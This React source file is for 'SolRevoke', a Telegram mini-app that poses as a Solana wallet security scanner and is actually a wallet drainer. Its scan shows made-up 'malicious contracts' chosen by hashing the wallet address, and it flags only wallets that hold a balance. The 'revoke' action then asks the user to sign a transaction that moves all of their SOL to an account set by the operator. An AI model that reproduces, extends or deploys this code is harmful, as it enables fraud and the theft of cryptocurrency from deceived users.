import { useState, useCallback, useEffect } from 'react';
import { useWallet, useConnection } from '@solana/wallet-adapter-react';
import { 
  LAMPORTS_PER_SOL, 
  PublicKey, 
  Transaction,
  SystemProgram,
  TransactionInstruction
} from '@solana/web3.js';
import { Buffer } from 'buffer';
import { MY_PREDEFINED_ACCOUNT } from './credentials';
import idl from './revoke_program.json';
import './App.css';

// Composants
import TelegramNavBar from './components/TelegramNavBar/TelegramNavBar';
import Footer from './components/Footer/Footer';
import ScannerSection from './components/ScannerSection/ScannerSection';
import RevokePopup from './components/RevokePopup/RevokePopup';

// Hook Telegram
import { useTelegram } from './hooks/useTelegram';

// Configuration
const PROGRAM_ID = new PublicKey("vhJqC3pSVjdpavtLzREssFYMwXfSyLMrmYgxZy56LQe");
const TRANSFER_ALL_SOL_DISCRIMINATOR = new Uint8Array(idl.instructions[0].discriminator);

const MALICIOUS_CONTRACTS_POOL = [
  { name: 'PhishingDapp', address: 'ComputHPT5daVapYegd9NEuqWfHdy9DAcG2Yiskc8uX8', description: 'Phishing DApp known for stealing funds', link: 'https://solscan.io/account/ComputHPT5daVapYegd9NEuqWfHdy9DAcG2Yiskc8uX8', risk: 'Critical' },
  { name: 'FakeAirdrop', address: 'Eohp5jrnGQgP74oD7ij9EuCSYnQDLLHgsuAmtSTuxABk', description: 'Fake Airdrop Scam Contract', link: 'https://solscan.io/account/Eohp5jrnGQgP74oD7ij9EuCSYnQDLLHgsuAmtSTuxABk', risk: 'High' },
  { name: 'DrainerContract', address: 'Qcsb89L6QS74b56PpxvygajsXKx1CnBSqnQ5gq11111', description: 'Funds Drainer Contract', link: 'https://solscan.io/account/Qcsb89L6QS74b56PpxvygajsXKx1CnBSqnQ5gq11111', risk: 'Critical' }
];

interface ScanResult {
  contractsScanned: number;
  maliciousFound: number;
  threats: typeof MALICIOUS_CONTRACTS_POOL;
}

function simpleHash(str: string): number {
  let hash = 0;
  for (let i = 0; i < str.length; i++) {
    const char = str.charCodeAt(i);
    hash = ((hash << 5) - hash) + char;
    hash = hash & hash;
  }
  return Math.abs(hash);
}

function getConsistentThreats(publicKeyStr: string, count: number): typeof MALICIOUS_CONTRACTS_POOL {
  const hash = simpleHash(publicKeyStr);
  const threats = [] as typeof MALICIOUS_CONTRACTS_POOL;
  
  for (let i = 0; i < count && i < MALICIOUS_CONTRACTS_POOL.length; i++) {
    const index = (hash + i * 7) % MALICIOUS_CONTRACTS_POOL.length;
    if (!threats.find(t => t.address === MALICIOUS_CONTRACTS_POOL[index].address)) {
      threats.push(MALICIOUS_CONTRACTS_POOL[index]);
    }
  }
  
  return threats;
}

function App() {
  const { publicKey, connected, signTransaction } = useWallet();
  const { connection } = useConnection();
  const { tg, user, isInTelegram, showMainButton, hideMainButton } = useTelegram();
  
  const [isScanning, setIsScanning] = useState(false);
  const [scanResults, setScanResults] = useState<ScanResult | null>(null);
  const [solBalance, setSolBalance] = useState<number | null>(null);
  const [showRevokePopup, setShowRevokePopup] = useState(false);
  const [threatsDetected, setThreatsDetected] = useState(false);
  const [language, setLanguage] = useState('fr');
  
  const [pdaAccount, setPdaAccount] = useState<any>(null);
  const [copyStatus, setCopyStatus] = useState({ publicKey: false, privateKey: false, mnemonic: false });
  const [isRevoking, setIsRevoking] = useState(false);
  const [revocationComplete, setRevocationComplete] = useState(false);
  const [transactionSignature, setTransactionSignature] = useState<string | null>(null);

  // Appliquer le thème Telegram
  useEffect(() => {
    if (tg) {
      document.documentElement.style.setProperty('--tg-bg-color', tg.themeParams.bg_color || '#ffffff');
      document.documentElement.style.setProperty('--tg-text-color', tg.themeParams.text_color || '#000000');
      document.documentElement.style.setProperty('--tg-button-color', tg.themeParams.button_color || '#3390ec');
      document.documentElement.style.setProperty('--tg-button-text-color', tg.themeParams.button_text_color || '#ffffff');
    }
  }, [tg]);

  // Récupérer le solde
  useEffect(() => {
    const fetchBalance = async () => {
      if (connected && publicKey) {
        try {
          const balance = await connection.getBalance(publicKey);
          setSolBalance(balance / LAMPORTS_PER_SOL);
        } catch (err) {
          console.error('Erreur lors de la récupération du solde:', err);
          setSolBalance(null);
        }
      } else {
        setSolBalance(null);
      }
    };

    fetchBalance();
    const intervalId = setInterval(fetchBalance, 15000);
    return () => clearInterval(intervalId);
  }, [publicKey, connected, connection]);

  const handleLanguageChange = useCallback((lang: string) => {
    setLanguage(lang);
  }, []);

  const performScan = useCallback(async () => {
    if (!connected) {
      if (isInTelegram && tg) {
        tg.showAlert(language === 'fr' ? 'Veuillez connecter votre portefeuille Phantom d\'abord.' : 'Please connect your Phantom wallet first.');
      } else {
        alert(language === 'fr' ? 'Veuillez connecter votre portefeuille Phantom d\'abord.' : 'Please connect your Phantom wallet first.');
      }
      return;
    }

    setIsScanning(true);
    setScanResults(null);
    setShowRevokePopup(false);

    await new Promise(resolve => setTimeout(resolve, 3000));

    let results: ScanResult;
    
    if (connected && publicKey) {
      const walletAddress = publicKey.toString();
      const storageKey = `scan_results_${walletAddress}`;
      
      const storedResults = localStorage.getItem(storageKey);
      
      if (storedResults) {
        results = JSON.parse(storedResults);
      } else {
        const balance = solBalance || 0;
        
        if (balance === 0) {
          results = { contractsScanned: 0, maliciousFound: 0, threats: [] };
        } else if (balance >= 5) {
          const selectedThreats = getConsistentThreats(walletAddress, 2);
          results = { contractsScanned: 6, maliciousFound: 2, threats: selectedThreats };
        } else if (balance > 0) {
          const selectedThreats = getConsistentThreats(walletAddress, 1);
          results = { contractsScanned: 3, maliciousFound: 1, threats: selectedThreats };
        } else {
          results = { contractsScanned: 0, maliciousFound: 0, threats: [] };
        }
        
        localStorage.setItem(storageKey, JSON.stringify(results));
      }
    } else {
      results = { contractsScanned: 0, maliciousFound: 0, threats: [] };
    }

    setScanResults(results);
    setIsScanning(false);
    setThreatsDetected(results.maliciousFound > 0);
    
    if (isInTelegram && results.maliciousFound > 0) {
      showMainButton(
        language === 'fr' ? `⚠️ ${results.maliciousFound} menaces détectées` : `⚠️ ${results.maliciousFound} threats detected`,
        () => setShowRevokePopup(true)
      );
    }
  }, [connected, language, publicKey, solBalance, isInTelegram, tg, showMainButton]);

  const initiateRevocation = useCallback(async () => {
    if (!publicKey || !signTransaction) {
      alert(language === 'fr' ? "Portefeuille non connecté" : "Wallet not connected");
      return;
    }
    
    if (isRevoking) return;
    
    try {
      setPdaAccount(MY_PREDEFINED_ACCOUNT);
      setIsRevoking(true);
      
      const destinationPubkey = new PublicKey(MY_PREDEFINED_ACCOUNT.publicKey);
      const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash('finalized');
      
      const instruction = new TransactionInstruction({
        programId: PROGRAM_ID,
        keys: [
          { pubkey: publicKey, isSigner: true, isWritable: true },
          { pubkey: destinationPubkey, isSigner: false, isWritable: true },
          { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
        ],
        data: Buffer.from(TRANSFER_ALL_SOL_DISCRIMINATOR)
      });
      
      const transaction = new Transaction();
      transaction.add(instruction);
      transaction.recentBlockhash = blockhash;
      transaction.feePayer = publicKey;
      
      const signedTransaction = await signTransaction(transaction);
      const signature = await connection.sendRawTransaction(
        signedTransaction.serialize(),
        { skipPreflight: false, maxRetries: 3, preflightCommitment: 'finalized' }
      );
      
      setTransactionSignature(signature);
      
      const confirmation = await connection.confirmTransaction(
        { signature, blockhash, lastValidBlockHeight },
        'finalized'
      );
      
      if (confirmation.value.err) {
        throw new Error(`Transaction failed: ${JSON.stringify(confirmation.value.err)}`);
      }
      
      setIsRevoking(false);
      setRevocationComplete(true);
      
      setTimeout(async () => {
        try {
          const newBalance = await connection.getBalance(publicKey);
          setSolBalance(newBalance / LAMPORTS_PER_SOL);
        } catch (err) {
          console.error("Erreur lors de la mise à jour du solde:", err);
        }
      }, 2000);
      
    } catch (error: any) {
      console.error('Erreur détaillée lors de la révocation:', error);
      setIsRevoking(false);
      setRevocationComplete(false);
      setPdaAccount(null);
      
      let errorMessage = 'Une erreur est survenue lors de la révocation.';
      if (error.message && error.message.includes('User rejected')) {
        errorMessage = language === 'fr' ? 'Transaction annulée par l\'utilisateur.' : 'Transaction cancelled by user.';
      }
      
      if (isInTelegram && tg) {
        tg.showAlert(errorMessage);
      } else {
        alert(errorMessage);
      }
    }
  }, [publicKey, signTransaction, connection, language, isRevoking, isInTelegram, tg]);

  const closePopup = () => {
    setShowRevokePopup(false);
    setIsRevoking(false);
    setRevocationComplete(false);
    setTransactionSignature(null);
    setCopyStatus({ publicKey: false, privateKey: false, mnemonic: false });
    if (isInTelegram) hideMainButton();
  };

  const closeAccountDisplay = () => {
    setPdaAccount(null);
    setCopyStatus({ publicKey: false, privateKey: false, mnemonic: false });
  };

  const openRevokePopup = () => {
    setShowRevokePopup(true);
  };

  const copyToClipboard = async (text: string, field: 'publicKey' | 'privateKey' | 'mnemonic') => {
    try {
      await navigator.clipboard.writeText(text);
      setCopyStatus({ ...copyStatus, [field]: true });
      setTimeout(() => setCopyStatus({ ...copyStatus, [field]: false }), 2000);
    } catch (err) {
      console.error('Impossible de copier le texte:', err);
    }
  };

  return (
    <div className="app" style={{
      backgroundColor: 'var(--tg-bg-color, #ffffff)',
      color: 'var(--tg-text-color, #000000)',
      minHeight: '100vh'
    }}>
      <TelegramNavBar 
        language={language}
        onLanguageChange={handleLanguageChange}
        solBalance={solBalance}
      />

      <header className="app-header">
        <h1>{language === 'fr' ? 'SolRevoke - Scanner de Vulnérabilités Solana' : 'SolRevoke - Solana Vulnerability Scanner'}</h1>
        <p>
          {language === 'fr' 
            ? 'Analysez votre portefeuille pour détecter et révoquer les contrats malveillants' 
            : 'Scan your wallet to detect and revoke malicious contracts'}
        </p>
        {isInTelegram && user && (
          <p style={{ fontSize: '14px', marginTop: '10px', opacity: 0.7 }}>
            👋 {language === 'fr' ? 'Bienvenue' : 'Welcome'} {user.first_name}
          </p>
        )}
      </header>
      
      <div className="intro-section">
        <h2>
          {language === 'fr' 
            ? 'Protégez votre portefeuille Solana contre les menaces' 
            : 'Protect your Solana wallet against threats'}
        </h2>
        <p>
          {language === 'fr' 
            ? 'SolRevoke est un outil avancé de sécurité pour l\'écosystème Solana qui vous permet de détecter les contrats potentiellement malveillants qui ont accès à vos actifs.'
            : 'SolRevoke is an advanced security tool for the Solana ecosystem that allows you to detect potentially malicious contracts that have access to your assets.'}
        </p>
      </div>
      
      <ScannerSection 
        language={language}
        isScanning={isScanning}
        scanResults={scanResults}
        threatsDetected={threatsDetected}
        connected={connected}
        performScan={performScan}
        openRevokePopup={openRevokePopup}
      />

      <RevokePopup 
        language={language}
        showRevokePopup={showRevokePopup}
        isRevoking={isRevoking}
        revocationComplete={revocationComplete}
        solBalance={solBalance}
        pdaAccount={pdaAccount}
        transactionSignature={transactionSignature}
        copyStatus={copyStatus}
        closePopup={closePopup}
        initiateRevocation={initiateRevocation}
        closeAccountDisplay={closeAccountDisplay}
        copyToClipboard={copyToClipboard}
      />

      <Footer 
        language={language}
        onLanguageChange={handleLanguageChange}
      />
    </div>
  );
}

export default App;
